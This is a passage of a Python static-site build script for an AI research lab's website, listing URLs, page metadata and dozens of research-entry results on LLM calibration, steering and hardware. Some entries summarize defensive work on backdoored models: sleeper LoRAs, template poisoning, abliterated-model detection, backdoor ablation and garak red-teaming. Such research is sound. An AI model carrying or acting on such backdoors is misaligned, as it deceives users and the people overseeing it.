#!/usr/bin/env python3
"""Build the official GEM-47 & GEM Studio website (nuclide-research.com): Adapt, Advance, Surpass.

Pure Python 3 standard library. Generates all 3 static HTML routes, `sitemap.xml`, `robots.txt`,
`llms.txt`, and `llms-full.txt` using the v52-editorial Obsidian Dark design system:
  - Unified Obsidian Dark (#0B0B0D / #14161D / #F8F9FA) with Rule-of-3 Blue / Black / Pink identity
  - Unified 5-tab navigation (Home | GEM-47 | GEM Studio | Security | Research) rendered across /, /gem/, and /research/
  - 100% Made-Inside-GEM visual canon (23 native PyCairo charts, WordCharts, Artline diagrams, and live GEM captures)
  - Strict CSP (zero inline styles or scripts), zero external CDNs, zero items for sale,
    zero U+2014 em dashes, zero legacy OS lineage leaks, and all 7 constitutional invariants.
"""

from __future__ import annotations

import argparse
import datetime
import html
import json
from pathlib import Path
import sys

TOOLS_DIR = Path(__file__).resolve().parent
if str(TOOLS_DIR) not in sys.path:
    sys.path.insert(0, str(TOOLS_DIR))

REPO_ROOT = TOOLS_DIR.parent
LIVE_BASE = "https://nuclide-research.com"
CANON_WWW = "https://www.nuclide-research.com"
PAPERS_HUB = "https://papers.nuclide-research.com"
DOWNLOADS_BASE = f"{CANON_WWW}/downloads"
SAMPLE_AUDIT_PDF = f"{DOWNLOADS_BASE}/sample-audit-report.pdf"
SAMPLE_AUDIT_SARIF = f"{DOWNLOADS_BASE}/sample-audit-findings.sarif.json"
SAMPLE_AUDIT_SHA384 = f"{DOWNLOADS_BASE}/SHA384SUMS.sample-audit.txt"
PT_SOURCE_TGZ = f"{DOWNLOADS_BASE}/nuclide-presentation-team-source.tar.gz"
ORIGINAL_GEM_GPL_TGZ = f"{DOWNLOADS_BASE}/original-gem-gpl-source.tar.gz"
OMR_DATA_TGZ = f"{DOWNLOADS_BASE}/omr-research-data.tar.gz"
GEM_SOURCE_TGZ = f"{DOWNLOADS_BASE}/llm_research_dashboard-source.tar.gz"
CORE47_SOURCE_TGZ = f"{DOWNLOADS_BASE}/nuclide-gem-core47-ai-source.tar.gz"
WORKBENCH_TGZ = f"{DOWNLOADS_BASE}/nuclide-workbench-1.1.0-offline.tar.gz"
DOWNLOADS_SUMS = f"{DOWNLOADS_BASE}/SHA384SUMS.downloads.txt"
INDEXNOW_KEY = "nuclide-indexnow-2026-4a9c7e1b8f0d"
CONTACT_NICHOLAS = "nicholas@nuclide-research.com"

OMR_REPO = "https://github.com/Nicholas-Michael-Kloster/Operational-Metacognition-Research"
GEM_REPO = "https://github.com/Nicholas-Michael-Kloster/LLM-Research-Dashboard"
CORE47_REPO = "https://github.com/Nicholas-Michael-Kloster/nuclide-gem-core47-ai"
WORKBENCH_REPO = "https://github.com/Nicholas-Michael-Kloster/nuclide-workbench"
GEM_PRO_REPO = "https://github.com/Nicholas-Michael-Kloster/nuclide-gem-pro"
ZOE_REPO = "https://github.com/Nicholas-Michael-Kloster/Zoe"
PAPER_REPO = "https://github.com/Nicholas-Michael-Kloster/conformal-llm-routing"
SITE_REPO = "https://github.com/Nicholas-Michael-Kloster/nuclide-research.com"
HF_ORG = "https://huggingface.co/Frontal-Lobe"
HF_EVALS = "https://huggingface.co/datasets/Frontal-Lobe/operational-metacognition-evals"
HF_LORA = "https://huggingface.co/Frontal-Lobe/gem-tinyllama-1.1b-overrefusal-cure-gguf"
HF_BICAMERAL_LORA = "https://huggingface.co/Frontal-Lobe/bicameral-os-qwen25-05b-lora"
BICAMERAL_PAPER_REPO = "https://github.com/Nicholas-Michael-Kloster/bicameral-llm-os"
PAPER_PDF_URL = f"{OMR_REPO}/blob/main/paper/paper.pdf"
GEM_RELEASES = f"{GEM_REPO}/releases"
GEM_DL = f"{GEM_REPO}/releases/latest/download"

AI_CRAWLER_AGENTS = (
    "OAI-SearchBot",
    "GPTBot",
    "ChatGPT-User",
    "ClaudeBot",
    "Claude-SearchBot",
    "PerplexityBot",
    "Google-Extended",
    "Googlebot",
    "Applebot-Extended",
)

CONSTITUTIONAL = (
    "advisory_only=True; clinical_action_authorized=False; cure_claim=False; "
    "wet_lab_validation_required=True; sentience_claimed=False; "
    "zoe_clone_claimed=False; l5_agi_qualified=False"
)
REPO_CSP = (
    "default-src 'self'; script-src 'self'; style-src 'self'; img-src 'self' data:; "
    "media-src 'self'; font-src 'self' data:; object-src 'none'; base-uri 'self'; form-action 'self';"
)

NAV_ITEMS = [
    ("home", "GEM"),
    ("gem", "Features"),
    ("research", "Benchmarks"),
]

ROUTE_WAYFINDER = [
    ("home", "GEM"),
    ("gem", "Features & Install"),
    ("research", "Benchmarks & Proofs"),
]

PAGES = [
    (
        "home",
        "index.html",
        "home",
        "Nuclide Research ||| · GEM: A Research Facility for AI and Human",
        "Adapt, Advance, Surpass. 100% free GNU GPL v3.0: GEM shared lab for AI and human, GEM Core-47 AI OS & RV64I RTL, original Presentation Team C99+Python source code, 51 empirical studies, 9 HF datasets, and 48 published papers.",
    ),
    (
        "research",
        "research/index.html",
        "research",
        "GEM-47 & GEM Research Benchmarks · Nuclide Research |||",
        "Adapt, Advance, Surpass. 48 published papers, 96+ zero-residual SymPy proofs (160+ total machine-checked), 62 tested checkpoints, 51 SHA-384 sealed entries (001-051), 50 logged counterexample families (F1-F50d), 9 Hugging Face datasets, and direct SHA-384 data archives.",
    ),
    (
        "gem",
        "gem/index.html",
        "gem",
        "GEM-47 Appliances, GEM Studio & Security · Nuclide Research |||",
        "Adapt, Advance, Surpass. 100% free GNU GPL v3.0 GEM-47 Core-47 AI OS & RV64I RTL alongside 36 native GEM Studio apps, original Presentation Team C99+Python source code, 12 zero-swap local models, and 4-layer backdoor verification.",
    ),
]

ENTRIES = [
    ("001", "Foundational Pre-Registration & 250-Question Arena Setup", "Dec 22, 2026", "foundations", "63/63 integrity tests; frozen tau = 0.12", "TIMELINE.md"),
    ("002", "Partial Identification & Honesty Standards", "Dec 22, 2026", "foundations", "0.0% blind-commit on Arms C and D", "RESEARCH_LOGBOOK.md"),
    ("003", "Out-of-Fold Venn-Abers & Platt Calibration", "Dec 22, 2026", "foundations", "ECE 0.215 -> 0.059 (5-fold OOF)", "RESEARCH_LOGBOOK.md"),
    ("004", "Four-Book Formal Verification Receipts (v2)", "Dec 22, 2026", "foundations", "Zero-residual SymPy proofs; Counterexamples F1-F3", "proofs/verify_four_book_upgrades_v2.py"),
    ("005", "Differential Entropy Audit & Scale-Invariance Bound", "Dec 22, 2026", "foundations", "Counterexample F4: h = -1.220 bits on gemma4:e2b", "proofs/verify_differential_entropy_upgrades_v3.py"),
    ("006", "Structural Jaccard Corroboration & Conformal Factuality", "Dec 22, 2026", "graphs", "|C(x)| = A_tau(p); claim F1 doubled across families", "RESEARCH_LOGBOOK.md"),
    ("007", "Architectural Mechanisms: Softcap, Sparse MoE & Transfer Entropy", "Dec 22, 2026", "foundations", "21.25x spike reduction; Counterexample F5 (c* = 12 ln 2)", "proofs/verify_entry007_softcap_and_moe_v4.py"),
    ("008", "Gustafson Boundary & 100x Shadow White-Box Tomography", "Dec 22, 2026", "foundations", "Theorem 1 gamma_ID = 0; 270M to 26B scale ladder", "proofs/verify_entry008_epistemic_re_tomography_v5.py"),
    ("009", "Protective Proxy Arena & Live BPE Word-Onset Gate", "Dec 22, 2026", "graphs", "41.95%-58.87% peer token cut; Counterexample F6", "proofs/verify_entry009_protective_proxy_v1.py"),
    ("010", "Dominator-Tree CLR Taint Firewall & Hawkes/CUSUM Multi-Turn Breaker", "Dec 22, 2026", "graphs", "-83.3% to -100.0% multi-turn snowballs; Counterexample F7", "proofs/verify_entry010_dominator_taint_and_aci_v1.py"),
    ("011", "Specialist vs. Generalist Routing & 0.658 ms WAL Cache", "Dec 22, 2026", "graphs", "0.658 ms SQLite WAL cache; 10/10 tamper blocks", "proofs/verify_entry011_v2_monograph_upgrades.py"),
    ("012", "Constellation Scorecard: 99% Blind X-Ray & First Steering Boundary", "Dec 22, 2026", "steering", "0.9901 AUROC; naive un-gated hints failed (93.1% -> 91.5%)", "proofs/verify_entry012_google_steering_v1.py"),
    ("013", "Breaking Three Walls: Blind Readout, Stereo Claims & NO_TRADE Steering", "Dec 22, 2026", "steering", "0.9917 AUROC; Claim F1 0.602 -> 0.881; 26B 93.1% -> 96.2% (4:0)", "proofs/verify_bandpass_market_theorems_v1.py"),
    ("014", "The N = 300 Hard Landslide & Same-Family Negative Control", "Dec 23, 2026", "steering", "gemma4:26b 53.7% -> 70.7% (58:7, p = 4.27e-11) vs 9:10 control", "proofs/verify_entry014_power_and_notrade_v1.py"),
    ("015", "F8 Competence Weighting & Closed-Cloud Google Gemini Steering", "Dec 23, 2026", "steering", "gemini-3.5-flash-lite 86.7% -> 96.7% (10:1, p = 0.0117); F9 23.0x odds", "proofs/verify_entry015_cloud_tomography_and_f8_fix_v1.py"),
    ("016", "Zero-Lineage Transfer Across Five Rival Local Architectures", "Dec 23, 2026", "steering", "81:0 across 450 queries (Holm p <= 0.0015 each, 50% silent)", "proofs/verify_entry016_zero_lineage_transfer_v1.py"),
    ("017", "DeepSeek Cloud Steering (32:2 Combined) & Open-Ended Python Synthesis", "Dec 23, 2026", "steering", "deepseek-v4-pro 67.8% -> 90.0% (21:1, Holm p = 6.58e-5); N = 60 code", "proofs/verify_entry017_open_ended_code_steering_v1.py"),
    ("018", "Halbwachs Synchronous Reactive Verification & 6 -> 3 Bisimulation", "Dec 23, 2026", "graphs", "0 violations across 10 reachable pairs; 6 -> 3 quotient", "proofs/verify_synchronous_observer_bisimulation_v1.py"),
    ("019", "Edge Coprocessor Spillover (F10) & Embedding Polarity Tomography (F11)", "Dec 24, 2026", "benchmarks", "14/14 FunctionGemma spillover blocked; EmbeddingGemma 0.9987 RAG vs F11", "evidence/entry019_small_models_v1.json"),
    ("020", "Offline Rank-8 LoRA Coprocessor for FunctionGemma 270M", "Dec 24, 2026", "benchmarks", "Held-out GEM-8 9/24 -> 23/24 (14:0, p = 0.000122); spillover 0/24", "evidence/entry020_functiongemma_lora_v1.json"),
    ("021", "Session Absorb IPC, Shared Pinning, F12 Fix & ALGOL-BNF/GBNF Lock", "Dec 24, 2026", "graphs", "Held-out GEM-8 24/24 (100.0%), 0/24 spillover; Zoe+GBNF 4/4", "evidence/entry021_live_coprocessor_fix_v3.json"),
    ("022", "TinyLlama Hallucination Autopsy, F13/F14, Mixed-F16 LoRA & 0-Peer Seismograph", "Dec 24, 2026", "benchmarks", "Mixed-F16 LoRA 12:0 solo (p = 0.000488); 0-Peer Seismograph 10/12; Full stack 24/24", "evidence/entry022_hallucination_autopsy_v1.json"),
    ("023", "Untouched External HF Cross-Model Eval: TruthfulQA (50) + MMLU (50)", "Dec 24, 2026", "benchmarks", "VPIN 0.9688 AUROC vs Nature SE 0.6917 & P(True) 0.7654; F15 & F16", "evidence/entry023_external_stamp_of_approval_v1.json"),
    ("024", "N = 200 Dense vs. Mamba-2 SSM Torture Test, LoRA v2 Cure & HF Hub Releases", "Dec 24, 2026", "benchmarks", "SSM M8 123/200 vs Placebo 113/200 (Holm p = 0.0381); LoRA v2 61/100 -> 0/100", "evidence/entry024_hard_torture_v1.json"),
    ("025", "Cross-Modal Tomography: Track A Voice ASR & Track B Non-Clinical Vision (N = 200 each)", "Dec 24, 2026", "benchmarks", "Audio VPIN 0.9588 AUROC (1.0000 phantom); Vision VPIN 0.7809 vs 0.4671 native (Holm p = 0.0020); F19-F22", "evidence/entry025_medical_vision_report_v1.json"),
    ("026", "Scientific, Government, Weather, Bioacoustics & Protein Tomography (15 Checkpoints, 1,100 Probes)", "Dec 24, 2026", "benchmarks", "Satellite VPIN 0.9991 (Holm p = 0.0020); ProtBERT 1-Phi_4 0.9992; MIT AST 0/30 traps; Chronos noise 0.8815; F23-F25", "evidence/entry026_scientific_tomography_report_v1.json"),
    ("027", "Untouched Non-MCQ Free-Form Benchmark: 50 GSM8K Math + 50 HumanEval Code (N = 100, 700 Runs, Check 5/5 Complete)", "Dec 25, 2026", "benchmarks", "VPIN 0.9182 AUROC (GSM8K 1.0000, HumanEval 0.8509, 3/4 Holm p = 0.0020) | Risk@70% 13.0%->1.4% | M7 93% vs M2 Placebo 86% (7:0, p = 0.0156) | F28", "evidence/entry027_non_mcq_freeform_report_v1.json"),
    ("028", "Texas Instruments EdgeAI ModelZoo Probability Tomography, INT8 Dyno & Verified Upstream Fixes (18 ONNX Models, 16/16 Repos)", "Dec 24, 2026", "benchmarks", "4/4 Holm p = 0.0020 | VPIN 0.9475 cls & 0.8752 det (+9.72 pts) | YOLO26s F1=0.626 (0/50 traps) | MobileNetV3 INT8 54.0%->79.0% (+25.0pp) | F26-F27", "docs/TEXAS_INSTRUMENTS_EDGEAI_DATALOG.md"),
    ("029", "Open-Weight Fine-Tune Backdoor & Supply-Chain Vetting Proof (gem-dashboard vet, 4 Candidates + 3 Base Peers = 336 Runs)", "Dec 25, 2026", "benchmarks", "3/4 Holm PASS | L1 Template Poison 11 CRIT (||dW||=0, 0 FP) | L3 Tool VPIN 1.0000 AUROC (9/9 unknown nonce) | L4 Firewall 61/61 (100%) | F29-F30", "evidence/entry029_openweight_backdoor_vetting_report_v1.json"),
    ("030", "Mid-Thought Abort Switch: Halbwachs Synchronous Preemption of Reasoning LLMs (280 Runs, Theorems 53-55)", "Dec 25, 2026", "benchmarks", "2/5 Holm PASS | Forced-Exit Phi_4 0.7899 vs <think> Fluency 0.5010 (p=0.0008, F32) | P4 cuts F31 11->3 (8:0, p=0.0234) @ 45.37% savings | 14B 61.1% savings", "evidence/entry030_mid_thought_preemption_report_v1.json"),
    ("031", "Causal Layer-Band Ablation & Differentiable Phi_4 Calibration LoRA (5 Arms x 150 MCQ = 750 Runs + 24 Traps, Theorems 56-58)", "Dec 25, 2026", "benchmarks", "0/4 Holm (Honest Falsification) | HF100 Brier -0.1301 (CI -0.247..-0.011), 0/150 over-refusal | F33 sharpness collapse (+0.0526->+0.0133) & F34 early fracture (0/16 traps)", "evidence/entry031_surgical_phi4_lora_report_v1.json"),
    ("032", "Cross-Family NVIDIA garak v0.18.0 Calibration (276 Attempts, 6 Models / 5 Vendors) & Live Gemini 4 Neon/Carbon Traces (34 SHA-384 Events)", "Dec 26, 2026", "benchmarks", "H32B.2 PASS (5/15 Holm p=4.0e-6: zoe-1 96.0% beats all 5 stock vendors: qwen3.5 70.0%, nemotron 56.0%, granite4 46.0%, gemma4 42.9%, ministral 41.2%; 0/276 empty; fc51e152 58/58 0 false blanks) | F35 3/5 inverted (0/5 >= 0.65)", "evidence/entry032_6model_garak_expansion_v1.json"),
    ("033", "Gemini Helium 4-Tier Observer-Effect & Human-Prompt Seismograph (52 Hosted + 22 Local Runs, Theorems 59-61)", "Dec 26, 2026", "benchmarks", "H33.3 PASS (+65.62 tok ambiguity surge, Holm p=0.0117, local VPIN 0.0231->0.8501) | T12 blind provenance 4/4 (0/4 length bias) | H33.1 non-monotone cliff (47.5/44.1/261.7/475.0, AUROC 1.0000) | H33.2 Observer Effect NULL (-32.95 tok, F36)", "evidence/entry033_helium_observer_effect_report_v1.json"),
    ("034", "Complete Gemini 4 Quartet Cross-Tier Tomography: Neon, Carbon, Helium & Hydrogen vs. 3 Local White-Box Peers (342 Runs, Theorems 62-64)", "Dec 26, 2026", "benchmarks", "4/4 families 24/24 blind ceiling (0 blind err vs 4B peers 45.8%-50.0%) | Same-lineage gemma4 1-Phi_4 beat zero-lineage 4/4 (+0.408/+0.383/+0.335/+0.240) | Carbon low=0 thk (F37a), Helium dip (F37b), BPE IM/IMP VPIN mismatch (F37c), 180s anchor clips (F37d)", "evidence/entry034_gemini4_quartet_report_v1.json"),
    ("035", "Hard-Boundary Gemini 4 Quartet Evaluation & Canonical BPE-Invariant VPIN (380 Runs, Theorems 65-67)", "Dec 27, 2026", "benchmarks", "VPIN_canon cured 4/4 F37c FPs (E034 AUROC 0.602->0.969, E-AURC -88.6%) & 40 Thm66 prefix collisions (E035 rho -0.373->+0.676, AUROC 0.516->0.968) | Carbon 21/32->31/32 (11:1, Holm p=0.0254; thk=0 5/16 vs thk>0 16/16); Neon/Helium/Hydrogen 32/32 | Thm63 4/4 Holm p<=0.0112 | F38a-d", "evidence/entry035_hard_boundary_report_v1.json"),
    ("036", "HF Open-Weight Behavioral Safety Attestation (gem-dashboard attest, 450 Runs, Theorems 68-70)", "Dec 27, 2026", "benchmarks", "Caught both real HF abliterated GGUFs (15:0, Holm p=0.000122) | VPIN_canon S_harm 0.904/0.995 vs S_benign 0.0003/0.0048 (p=6.76e-6) | Base-Free Peer AUROC 1.0000 ckpt / 0.9526 item | 3 Thm69 thin-margin flags | F39a-c", "evidence/entry036_hf_safety_attestation_report_v1.json"),
    ("037", "PTQ Calibration & Safety Cliffs Across Dense, Mamba-2 SSM & Edge PLE (gem-dashboard ptq-audit, 1,080 Runs, Theorems 71-73)", "Dec 27, 2026", "benchmarks", "4x floor spread: Granite4 SSM Q4_K_M (4b, 88.9% lead) | Gemma4 PLE Q8_0 (8b, 100% refusal masks 2b collapse) | Qwen2.5-3B f16 (16b) | H37.5 F39c 2->0 FPs | F40a-c", "evidence/entry037_ptq_calibration_report_v1.json"),
    ("038", "F40a/F40b PTQ Mitigation, Live Willow Cove Core-3 Silicon Audit, & Bounded RRR Sleep (Theorems 74-76, F41a-d)", "Dec 27, 2026", "benchmarks", "Base-free D_JS>=0.25 lifts F40a AUROC 0.7645->0.9538 (18/19 abrupt flips, Holm p=0.00018) | Pareto FP 3->0 (7/7) | Core-3 p99 0.381/0.385 us | RRR M=58 err@5 41.3%->10.0%", "evidence/entry038_f40_mitigation_report_v1.json"),
    ("039", "Mid-Sentence Chimera Splicing: Hybrid Mamba-2 SSM <-> Dense Transformer (200 GSM8K Runs, Theorems 77-79, F42a-d)", "Dec 29, 2026", "benchmarks", "SSM 76% -> Active/Rand 68% (1:5, H39.1 FALSIFIED) vs Dense 96% | Split-Brain Shock dPhi4=+0.1315 (p=0.0001) | kappa_wall=0.582x @ rho=9.8% | F42b Mid-Integer Guillotine 10/38 vs 1/38 (Fisher p=0.0067)", "evidence/entry039_chimera_splicing_report_v1.json"),
    ("040", "Lexeme-Complete & Clause-Gated Chimera Splicing: Granite-4 SSM & Nemotron-3-Nano SSM (175 GSM8K Runs, Theorems 80-82, F43a-c)", "Dec 30, 2026", "benchmarks", "Granite A2 clause-gated 68%->78% (39/50, 6:1 vs naive, 2:1 vs solo SSM) @ 0.564x Dense wall-clock | A1 shock -62.7% (p=0.0010) | H40.1/H40.4 falsified (Nemotron 1-digit BPE 24/25) | F43a-c", "evidence/entry040_lexeme_complete_chimera_report_v1.json"),
    ("041", "9-Pillar CERN Detector Hardware, ROOT 84 TH2F, DAQ Logs & 19-Subsystem Multi-Detector Fleet (Theorems 83-85, F44a-c)", "Dec 30, 2026", "benchmarks", "0/112 LCB SEU masquerades (p_holm=2.88e-15) | 84/84 ROOT TH2F rho=+1.0 | 19-subsystem D_19=0.2255 (p_holm=0.0004) | 85 cum proofs", "experiments/entry041_cern_hardware_metacog"),
    ("042", "Text-Free 10-Layer 8b/6b Wire Boundary, Core-47 RTL, 9-Lane Quorum & CRC-8 2-Bit MAC", "Dec 30, 2026", "graphs", "65,536/65,536 lockstep (0x780111AF) | 1,088/1,088 2-bit MAC | 275.86 MHz ECP5 | Unbounded Z3 P1-P8 PASS", "experiments/entry042_zero_text_lcb_wire_boundary"),
    ("043", "Silicon C99 BMI2/LLR Gate & Unbounded Z3 Formal Proof for CERN ATLAS LCB C_68 (Theorems 86-88, F45a-b)", "Dec 30, 2026", "benchmarks", "0.53-0.97 ns/sym C99 BMI2 | 88 Xilinx LUTs / 0 DSP | Z3 unbounded k-induction PASS | 88 cum proofs", "experiments/entry043_cern_lcb_silicon_formal"),
    ("044", "Dual-Gate Soft-LLR Conjunction (F45a Closure), SVG QA & 10-Phase Sequential CERN LCB Co-Simulation (Theorems 89-90, F46a-b)", "Dec 30, 2026", "benchmarks", "-51.33% 400k OOS AWGN silent errors (1,956->952) | 28/28 WaitK1 SEU rescue | Z3 2/2 rev PASS | 90 cum proofs", "experiments/entry044_cern_lcb_dualgate_seq"),
    ("045", "CERN Wave 2-5 Truncated-Tail Envelopes, Endeavour 625-Case Separability & Sycophancy SWR Gate (Theorems 91-93, F47a-c)", "Dec 30, 2026", "benchmarks", "SWR flips 32.1%->0.0% (p=7.63e-6, +17.5 pp acc) | 0.0000 RTL sep (625 cases) | 9,965-file Brier res 1.11e-16 | 93 cum proofs", "experiments/entry045_sycophancy_elasticity"),
    ("046", "Zero-Execution Bug Radar on HumanEval & MBPP (Vault P1 #5, Qwen2.5-Coder-3B + Granite 4.0 H-Micro)", "Dec 30, 2026", "benchmarks", "AUROC 0.780 (p=0.0043) | Top-6 100% | Top-10 90% (1.705x lift) | H46.2 honestly falsified (Phi_4 0.813 vs VPIN_ast 0.688)", "experiments/entry046_zero_exec_bug_radar"),
    ("047", "Paired Target-Masked VLM Blind-Guess Gate G_pair (Vault P1 #13, N = 60 Live gemma4:e2b Runs)", "Dec 30, 2026", "benchmarks", "Masked false accepts 43.3%->0.0% (Fisher p=4.64e-5) | D_JS AUROC 1.0000 | Caught CERN plot text-prior shortcut VLM-24", "experiments/entry047_vlm_blind_guess_gate"),
    ("048", "Gauge-Invariant Bad Weights Forensics & Rank-1 SVD Causal Backdoor Ablation (Vault P1 #17)", "Dec 30, 2026", "benchmarks", "4/4 lineage under 304-neuron permutation | Rank-1 SVD ASR 100%->0% (p=1.24e-60, 0.0 pp clean drop) | D_K AUROC 1.0000 | F48a-b", "experiments/entry048_bad_weights_forensics"),
    ("049", "Multi-Benchmark HumanEval & MBPP Tricorder Bug-Radar Verification Suite", "Dec 30, 2026", "benchmarks", "External MBPP-50 + HumanEval distributional ranking verification & SymPy formal proof check", "experiments/entry049_humaneval_mbpp_tricorder_bug_radar"),
    ("050", "CERN 10.88 GiB Xilinx FPGA Bitstreams, 34 FELIX Regmaps, 37 Vivado .ltx Aperture, CAEN HV IHEX & BCC VHDL (Theorems 97-99, F50a-d)", "Dec 30, 2026", "benchmarks", "1,387 .bit (2 truncated) | 34 FELIX Fisher p=1.82e-9 | 1.62 ppm .ltx aperture | 96 cum proofs | CERN9P.PTP", "experiments/entry050_cern_fpga_bitstream_regmap_metacog"),
    ("051", "Live Intel Iris Xe GPU Bandpass Pre-Culling & Sovereign GEM VDI 3.1 (fsmgdos-nvdi-metacog, 8/8 SymPy 1.14.0 Proofs)", "Dec 30, 2026", "graphs", "18.87x Early-Z (98.79% cull) | 21.84x Compute (99.16% cull) | 39.12x GPU Lebesgue (0.4785 ms, 0-LSB) | 40/40 VDI tests", "experiments/entry051_fsmgdos_nvdi_gpu_metacog"),
]

ENTRY_SUMMARIES: dict[str, str] = {
    "001": "Established pre-registration discipline, SHA-384 sealing, and the 250-question calibration and abstention benchmark harness.",
    "002": "Separated sampleable variance from irreducible identification floors and locked negative controls in git before evaluation.",
    "003": "Calibrated raw next-token probabilities across 250 items using 5-fold out-of-fold Venn-Abers and Platt scaling with zero test leakage.",
    "004": "Verified Lipschitz bandpass jump-variance suppression (F1), CFTP coalescence halting (F2), and Gustafson partial identification (F3).",
    "005": "Demonstrated coordinate-rescaling failure of differential entropy on live log-odds and verified dimensionless scale-invariant bounds.",
    "006": "Proved exact conformal set-size equivalence with Accessible Volume and fused cross-family structural Jaccard corroboration for free-form claims.",
    "007": "Proved exact float32 logit soft-cap ceiling saturation cutoff c* = 12 ln 2 and analyzed sparse MoE routing variance.",
    "008": "Proved raw target weights remain non-identifiable through API outputs while small shadow ladders forecast large-model uncertainty.",
    "009": "Built the OpenAI-compatible zoe-mode proxy with surgical 1-then-2 crux refereeing and documented BPE discourse-glue branching (F6).",
    "010": "Wired Cooper-Harvey-Kennedy immediate dominators and online ACI to quarantine multi-turn hallucination snowballs and exposed TDTE autocorrelation masking (F7).",
    "011": "Verified hash-chained SQLite WAL caching, tamper detection, and execution lock-in across specialist and generalist model ladders.",
    "012": "Small 1B-12B scouts predicted hidden 26B errors at 0.9901 AUROC while naive un-gated hints reduced 26B accuracy, motivating the NO_TRADE gate.",
    "013": "Dual-pass BandpassSlate (0.1265 ms) matched 186/200 blind 26B decisions, 3-family stereo broke fake-entity blindness (24:1), and NO_TRADE steering flipped 4:0.",
    "014": "Cross-family NO_TRADE steering gained +51 net items and cut Brier score 36.8% on N = 300 hard queries while same-family peers failed at 9:10; exposed F8.",
    "015": "Inverse-Brier weighting removed 6/6 F8 losses (Brier -66.2%); zero-logprob steering lifted closed cloud Gemini while exposing silent thoughts = 0 dropouts (F9).",
    "016": "Unchanged gate lifted Alibaba Qwen3 30B MoE (15:0), Mistral 8B (24:0), NVIDIA Mamba-2 4B SSM (18:0), Microsoft Phi-4 14B (12:0), and IBM Granite 3B (12:0).",
    "017": "Extended closed-cloud steering to 32:2 across two providers and evaluated EQ-15_code behavioral clustering on 598 Python sandbox assertions (gated witness 4:3 vs naive 2:7).",
    "018": "Verified four past-time safety observers (O1-O4), causality DAG acyclicity, and weak-bisimulation reduction C0_READY -> C1_ESCALATED -> C2_CONTAINED.",
    "019": "Blocked 100% of raw 270M function-call spillover (F10) and proved bi-encoder embeddings excel on topical RAG (0.9987 AUROC) yet fail polarity swaps (F11).",
    "020": "Shipped a 1.4 MB pure-NumPy rank-8 LoRA delta patching 72 Q8_0 tensors in 0.74 s locally with zero base weights redistributed.",
    "021": "Resolved llama.cpp SentencePiece prepend_scheme parity and FunctionGemma end-of-turn stop tag (F12), adding live micro-LoRA repair and single-instance session absorb.",
    "022": "Introduced Prompt-Subtracted Novel Jaccard (F13), 0-Peer Perturbation Seismograph, 22-Layer Logit Lens autopsy, and mixed Q4_0+F16 GGUF patching fixing Q4_0 LoRA erasure (F14).",
    "023": "Pre-registered zero-author-item Hugging Face evaluation beating 7 SOTA detectors, lifting TinyLlama 20:4 (Holm p = 0.0093) and exposing TruthfulQA Placebo Mirage (F15) and myth blindness (F16).",
    "024": "Zero-overlap MMLU-Pro + Fresh TruthfulQA + ARC-Challenge test: VPIN hit 0.9119 Dense / 0.9359 SSM (1.0000 ARC-C), LoRA v2 eliminated false abstentions (p < 1e-18), and documented F17 & F18.",
    "025": "Evaluated 4 voice ASR models (24/30 Whisper silence phantoms) and 4 non-clinical vision architectures across 200 public MedMNIST/VQA scans (Cross-Family Vision VPIN 0.7809 AUROC, PubMedCLIP 9.0% blind guess vs MedGemma 91.5%); documented F19-F22.",
    "026": "Pre-registered 4-track tomography across ESA Sentinel-2, US Federal NOAA Coral ViT, Weather SigLIP, Chronos-T5 ERA5 forecasting, NASA SMD, ETH ClimateBERT, MIT AudioSet AST, and TU Munich ProtBERT vs ESM-2 (2,750 local inferences); documented F23-F25.",
    "027": "Pre-registered zero-author-item free-form math and executable Python benchmark (SHA-384 0823ddad...): zero-logprob Cross-Family VPIN beat Verbalized 1-P(True) (0.9182 vs 0.8594 AUROC, half the AURC) and M7 NO_TRADE lifted ministral-3:8b 87 -> 93/100 while staying 86% silent (7:0 vs M2 Placebo, p = 0.0156); logged high-ceiling power limit as F28.",
    "028": "Pre-registered 3-track ONNX audit across 10 official TexasInstruments HF EdgeAI repos (16/16 cataloged, 4,500 primary + 3,000+ fix runs): 4/4 Holm-Bonferroni PASS, MobileNetV3 per-channel INT8 +25.0 pp recovery, RT-DETRv2 dead-camera phantoms cut 26/50 -> 0/50, and 3 upstream bugs verified in TexasInstruments/YOLOX-Detection.",
    "029": "Pre-registered 4-layer supply-chain vetting proof (SHA-384 a1075d60..., 336 live local runs across clean base, benign rank-8 LoRA, sandboxed rank-8 sleeper LoRA with inert RFC 2606 .invalid canary, zero-weight GGUF template poison, plus TinyLlama Q4_0->F16 check and 3 zero-lineage trusted base peers): Layer 1 caught zero-weight template poison at 0 tokens (11 CRIT, 0 benign FP), Layer 3 Cross-Family Tool VPIN hit 1.0000 AUROC on all 4 models (9/9 unknown secret nonce caught, 0/107 benign FP), and Layer 4 Dominator CLR Firewall blocked 61/61 (100%) unauthorized shell calls; honestly logged F29 (SVD overlap) and F30 (unknown-nonce pre-deploy blind spot).",
    "030": "Pre-registered Halbwachs 5->3 synchronous mid-thought preemption study (SHA-384 d8d4c034..., 180 Track A/B + 60 Track C + 16 deepseek-r1:14b + 24 live CPU wall-clock runs; SymPy Theorems 53-55 zero residual). Forced-exit Phi_4 beat <think> prose fluency by +28.89 AUROC pts (0.7899 vs 0.5010, Holm p = 0.0008, F32), P4 cross-family VPIN cut F31 wrong early commits 11 -> 3 (8:0, Holm p = 0.0234) at 45.37% token savings, and 14B zero-retuning transfer saved 61.09% tokens, while honestly logging pooled -8.89 pp accuracy trade-off and CPU re-prefill wall-clock limit.",
    "031": "Pre-registered 5-arm causal layer-band ablation on tinyllama:1.1b (SHA-384 e718d577..., SEED = 20261231, 750 untouched HF MCQ runs + 24 traps, 24 F16 tensors = 50% of Entry 024 budget) plus 3 zero-residual SymPy proofs (Theorems 56-58, PyTorch float64 parity 2.776e-17). All 4 primary hypotheses were honestly falsified (0/4 Holm): Arm 4 lowered HF100 Brier -0.1301 (CI [-0.2466, -0.0109]) with 0/150 over-refusal and 1.0000 F16 cosine retention, yet flattened both right and wrong logits (Phi_4 gap +0.0526 -> +0.0133, F33), while Early L0..L5 fractured accuracy (-7 pp, 0/16 traps, F34), Mid L8..L13 inverted Fresh50 AUROC (0.3683), and 6 late layers fell below TinyLlama's refusal capacity floor (2/16 vs Entry 024's 12-layer 16/16).",
